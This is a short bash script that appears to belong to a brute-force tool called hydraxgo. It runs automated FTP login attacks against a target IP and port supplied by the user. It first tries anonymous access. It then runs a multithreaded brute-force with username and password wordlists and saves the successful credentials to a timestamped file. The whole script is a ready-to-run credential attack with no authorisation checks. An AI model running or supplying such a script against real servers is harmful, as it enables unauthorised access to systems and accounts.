#!/bin/bash

# Quick FTP brute-force test script
# Usage: ./quick-ftp-test.sh <target_ip>

if [ $# -eq 0 ]; then
    echo "Usage: $0 <target_ip> [port]"
    echo "Example: $0 192.168.1.100"
    echo "Example: $0 192.168.1.100 2121"
    exit 1
fi

TARGET=$1
PORT=${2:-21}

echo "🚀 Starting FTP brute-force against $TARGET:$PORT"
echo "📁 Using example wordlists..."

# Check if hydraxgo exists
if [ ! -f "../hydraxgo" ]; then
    echo "❌ hydraxgo binary not found. Please build it first:"
    echo "   cd .. && go build -o hydraxgo ."
    exit 1
fi

# Test anonymous login first
echo "🔍 Testing anonymous FTP access..."
../hydraxgo -t $TARGET -s $PORT -m ftp -l anonymous -p "" -v

echo ""
echo "🔍 Starting brute-force attack..."

# Run the attack
../hydraxgo -t $TARGET -s $PORT -m ftp \
    -L ftp-usernames.txt \
    -P common-passwords.txt \
    -T 5 -w 20s -v \
    -o ftp_results_$(date +%Y%m%d_%H%M%S).txt

echo "✅ Attack completed. Check the results file for successful logins."